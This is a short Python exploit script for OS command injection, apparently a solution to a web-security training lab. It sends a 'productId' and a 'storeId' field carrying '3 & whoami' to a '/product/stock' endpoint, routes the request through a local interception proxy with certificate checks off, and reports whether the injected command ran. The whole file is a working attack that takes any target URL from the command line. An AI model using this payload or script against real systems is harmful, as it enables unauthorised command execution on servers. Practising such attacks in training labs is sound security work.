import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080',}
def command_injection(s,url):
	path='/product/stock'
	command='3 & whoami'
	data={'productId':'2','storeId':command}
	response=s.post(url+path,data=data,verify=False,proxies=proxies)
	soup=BeautifulSoup(response.text,'html.parser')
	result=soup.find(string=re.compile(r'.*peter.*'))
	if 'not found' in response.text:
		print(f"[-] Command injection not successful,Wrong command {command}")
		sys.exit(-1)
	else:
		print(f"[+] Command injection successful for whoami command response is {result}")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vulnerable_website.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	command_injection(s,url)
